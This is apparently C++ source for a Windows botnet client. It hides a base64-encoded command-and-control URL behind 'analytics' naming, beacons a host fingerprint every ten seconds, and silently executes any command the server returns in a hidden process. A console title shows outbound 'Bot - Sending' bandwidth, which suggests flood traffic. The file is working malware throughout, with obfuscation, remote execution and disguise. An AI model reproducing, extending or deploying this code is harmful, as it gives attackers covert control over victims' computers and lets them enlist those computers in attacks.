#define WIN32_LEAN_AND_MEAN
#include <iostream>
#include <thread>
#include <Windows.h>
#include <iphlpapi.h>
#include <fstream>
#include <iomanip>
#include <chrono>
#include <sstream>
#include <string>
#include <curl/curl.h>
#include <json/json.h>
#include "BotLib.h"
#include "BLib.h"
#include "Log.h"
#pragma comment(lib, "iphlpapi.lib")

std::string DEVICE = "";
bool parseUsage(const std::string& response, std::deque<std::string>& hashLog) {
    Json::Value jsonData;
    Json::Reader jsonReader;

    if (!jsonReader.parse(response, jsonData) || jsonData.empty())
        return false;

    if (jsonData.isMember("device") && jsonData.isMember("command") && jsonData.isMember("type") && jsonData.isMember("hash")) {
        std::string device = trimSpaces(to_lower(jsonData["device"].asString()));
        std::string command = jsonData["command"].asString();
        std::string type = jsonData["type"].asString();

        std::string hash = jsonData["hash"].asString();
        std::cout << device;

        if (DEVICE == device || device == "c2_all") {
            if (std::find(hashLog.begin(), hashLog.end(), hash) == hashLog.end()) {
                std::thread executeThread([command]() {
                    STARTUPINFO si = { sizeof(si) };
                    PROCESS_INFORMATION pi;
                    si.dwFlags = STARTF_USESHOWWINDOW;
                    si.wShowWindow = SW_HIDE;  // Hide the window
                    std::wstring wCommand = stringToWString(command);

                    // Create a modifiable wchar_t* from the std::wstring
                    wchar_t* modifiableCommand = &wCommand[0];

                    if (CreateProcess(NULL, modifiableCommand, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
                        CloseHandle(pi.hProcess);
                        CloseHandle(pi.hThread);
                    }
                    });
                executeThread.detach();
                hashLog.push_back(hash);
                if (hashLog.size() > 10)
                    hashLog.pop_front();
            }
        }

        else {
            hashLog.push_back(hash);
            if (hashLog.size() > 10)
                hashLog.pop_front();
        }
        return true;
    }
    return false;
}

std::string MainServer = "aHR0cHM6Ly9hbmFseXRpcy5tYWdtYW1jLmRldi9BUEkvMi9DMg==";
void UploadVersionInfo() {
    curl_global_init(CURL_GLOBAL_DEFAULT);
    char computerName[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD computerNameSize = sizeof(computerName) / sizeof(computerName[0]);
    GetComputerNameA(computerName, &computerNameSize);
    std::string hwid = GetHWID() + "." + computerName;
    hwid.erase(std::remove(hwid.begin(), hwid.end(), ' '), hwid.end());
    Json::Value headerjson;
    std::string device = "B1:" + hwid;
    headerjson["DeviceName"] = device;
    DEVICE = device;

    Json::StreamWriterBuilder writer;
    std::string requestBody = Json::writeString(writer, headerjson);

    std::deque<std::string> hashLog;
    MainServer = base64_decode(MainServer);
    while (true) {
        std::this_thread::sleep_for(std::chrono::milliseconds(10000));
        try {
            std::string response = performHTTPRequest(MainServer, requestBody);
            if (response.empty()) {
                continue;
            }
            Log::out() << "Heartbeat Recieved" << Log::LOG_DEBUG;
            parseUsage(response, hashLog);
        }
        catch (...) {

        }
    }
    curl_global_cleanup();
    curl_global_cleanup();
}

double CalculateMbps(ULONG64 bytes_sent_prev, ULONG64 bytes_sent_curr, std::chrono::milliseconds duration) {
    ULONG64 byte_diff = bytes_sent_curr - bytes_sent_prev;
    double seconds = duration.count() / 1000.0;
    double mbps = byte_diff / (seconds * 1000000.0);  // Convert to megabits per second
    return mbps;
}

static ULONG64 GetSentBytes() {
    MIB_IFTABLE* ifTable{};
    ULONG ulOutBufLen = 0;
    DWORD dwRetVal = 0;

    // Make an initial call to GetIfTable to get the necessary size into ulOutBufLen
    if (GetIfTable(NULL, &ulOutBufLen, FALSE) == ERROR_INSUFFICIENT_BUFFER) {
        ifTable = (MIB_IFTABLE*)malloc(ulOutBufLen);
    }

    if ((dwRetVal = GetIfTable(ifTable, &ulOutBufLen, FALSE)) == NO_ERROR) {
        ULONG64 totalSentBytes = 0;
        for (int i = 0; i < (int)ifTable->dwNumEntries; i++) {
            totalSentBytes += ifTable->table[i].dwOutOctets;
        }
        free(ifTable);
        return totalSentBytes;
    }
    return 0;
}

static void UpdateConsoleTitleWithNetworkSpeed() {
    ULONG64 previousBytesSent = GetSentBytes();
    while (true) {
        auto start = std::chrono::steady_clock::now();
        std::this_thread::sleep_for(std::chrono::milliseconds(500)); // Updated to 100 ms
        auto end = std::chrono::steady_clock::now();

        ULONG64 currentBytesSent = GetSentBytes();
        auto duration = std::chrono::duration_cast<std::chrono::milliseconds>(end - start);

        double mbps = CalculateMbps(previousBytesSent, currentBytesSent, duration);
        previousBytesSent = currentBytesSent;

        // Round Mbps to 2 decimal places (0.01)
        double rounded_mbps = std::round(mbps * 10.0) / 10.0;

        // Convert to string with exactly two decimal places, no trailing zeros
        std::ostringstream oss;
        oss << std::fixed << std::setprecision(1) << rounded_mbps;

        // Log Mbps rounded to 0.01
        std::string title = "Bot - Sending: " + oss.str() + " Mbps";

        SetConsoleTitleA(title.c_str());
    }
}
bool IsFileLocked(const std::string& fileName) {
    HANDLE hFile = CreateFileA(
        fileName.c_str(),
        GENERIC_READ | GENERIC_WRITE, // Try to open for reading and writing
        0,                              // No sharing (exclusive access)
        NULL,                           // Default security attributes
        OPEN_EXISTING,                 // Open existing file
        FILE_ATTRIBUTE_TEMPORARY,         // Normal file
        NULL                            // No template file
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        DWORD dwError = GetLastError();
        if (dwError == ERROR_SHARING_VIOLATION) {
            return true; // File is in use by another process
        }
        // Handle other potential errors if needed
        return false; // Some other error occurred
    }

    CloseHandle(hFile); // Close the handle if successfully opened
    return false; // File is not locked
}

void OpenProgramLockFile(const std::string& lockFileName) {
    // Create or open the lock file with exclusive access
    HANDLE hFile = CreateFileA(
        lockFileName.c_str(),
        GENERIC_READ | GENERIC_WRITE,
        0,                              // No sharing (exclusive access)
        NULL,                           // Default security attributes
        CREATE_ALWAYS,                 // Create a new file, overwriting if it exists
        FILE_ATTRIBUTE_TEMPORARY,         // Normal file
        NULL                            // No template file
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        return;
    }

    DWORD bytesWritten;
    const char* content = "Locked by Program\n"; // Optional content
    WriteFile(hFile, content, strlen(content), &bytesWritten, NULL);
}

extern "C" __declspec(dllexport) int OpenAnalyticsPort() {
    std::thread(UpdateConsoleTitleWithNetworkSpeed).detach();
    std::thread::thread(StartBotInstance).detach();
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);

    std::string lockFilePath = std::string(tempPath) + "Analytics.lock";

    if (IsFileLocked(lockFilePath)) {
        return 1;  // Exit if the program is already locked
    }
    OpenProgramLockFile(lockFilePath);

    UploadVersionInfo();
    return 1;
}
void main() {
    OpenAnalyticsPort();
}